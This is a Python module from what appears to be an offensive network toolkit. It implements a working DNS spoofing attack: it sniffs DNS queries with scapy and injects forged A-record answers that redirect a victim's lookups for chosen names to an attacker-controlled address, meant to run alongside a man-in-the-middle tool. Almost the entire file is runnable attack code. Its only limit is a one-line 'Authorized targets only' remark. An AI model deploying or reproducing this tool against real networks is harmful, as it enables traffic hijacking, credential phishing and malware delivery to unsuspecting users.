"""dnsspoof — answer DNS queries with forged records during a MITM.

Sniffs DNS queries on an interface and, for names matching a pattern, injects a
forged A-record response pointing at an address you choose. Most useful while
`mitm` is redirecting the victim's traffic through this host.

Authorized targets only. Needs root.
"""
from __future__ import annotations

import asyncio
import fnmatch
import queue
from typing import AsyncIterator

from ..base import NetTool
from ..models import Category, Danger, Event, Param, ParamType, ToolSpec


class DnsSpoof(NetTool):
    spec = ToolSpec(
        id="dnsspoof",
        name="DNS Spoof",
        category=Category.MITM,
        danger=Danger.OFFENSIVE,
        summary="Reply to DNS queries for matching names with a forged A record.",
        doc="""
        Sniffs DNS queries on an interface and, for names matching a glob (e.g.
        *.example.com or *), injects a forged A-record reply pointing at an address
        you choose — redirecting the victim to a host under your control. Works only
        while you are in-path, so run `mitm` first. Needs root. Authorized targets
        only.
        """,
        requires=["scapy"],
        needs_root=True,
        params=[
            Param("interface", required=True, help="Interface to sniff on.",
                  placeholder="en0 / eth0"),
            Param("domain", required=True,
                  help="Name glob to spoof (e.g. *.example.com or *).",
                  placeholder="*.example.com"),
            Param("redirect_to", required=True,
                  help="IP to answer matching queries with.",
                  placeholder="192.168.1.100"),
        ],
    )

    async def run(self, **params) -> AsyncIterator[Event]:
        p = self._coerce(params)
        iface, pattern, spoof_ip = p["interface"], p["domain"], p["redirect_to"]
        if not (iface and pattern and spoof_ip):
            yield Event.error("interface, domain, and redirect_to are all required")
            return
        try:
            from scapy.all import (  # type: ignore
                AsyncSniffer, IP, UDP, DNS, DNSRR, send,
            )
        except ImportError:
            yield Event.error("scapy not installed — pip install scapy")
            return

        events: "queue.Queue[str]" = queue.Queue()

        def handle(pkt) -> None:
            # Only DNS queries (qr=0) with a question section.
            if not (pkt.haslayer(DNS) and pkt.getlayer(DNS).qr == 0):
                return
            try:
                qname = pkt[DNS].qd.qname.decode().rstrip(".")
            except Exception:
                return
            if not fnmatch.fnmatch(qname, pattern):
                return
            resp = (
                IP(dst=pkt[IP].src, src=pkt[IP].dst)
                / UDP(dport=pkt[UDP].sport, sport=53)
                / DNS(
                    id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                    an=DNSRR(rrname=pkt[DNS].qd.qname, ttl=60, rdata=spoof_ip),
                )
            )
            try:
                send(resp, iface=iface, verbose=0)
                events.put(f"spoofed {qname} -> {spoof_ip} (to {pkt[IP].src})")
            except Exception as exc:  # noqa: BLE001
                events.put(f"send failed for {qname}: {exc}")

        sniffer = AsyncSniffer(iface=iface, filter="udp port 53", prn=handle, store=False)
        try:
            sniffer.start()
        except PermissionError:
            yield Event.error("permission denied — sniffing needs root (sudo)")
            return
        except Exception as exc:  # noqa: BLE001
            yield Event.error(f"could not start sniffer: {exc}")
            return

        yield Event.line(f"; sniffing {iface}, spoofing '{pattern}' -> {spoof_ip}")
        yield Event.status("running — cancel the job to stop")
        count = 0
        try:
            while True:
                try:
                    msg = events.get_nowait()
                    count += 1
                    yield Event.line(f"[{count}] {msg}")
                except queue.Empty:
                    await asyncio.sleep(0.2)
        except asyncio.CancelledError:
            sniffer.stop()
            yield Event.result({"spoofed": count}, text=f"stopped — {count} answers sent")
            raise
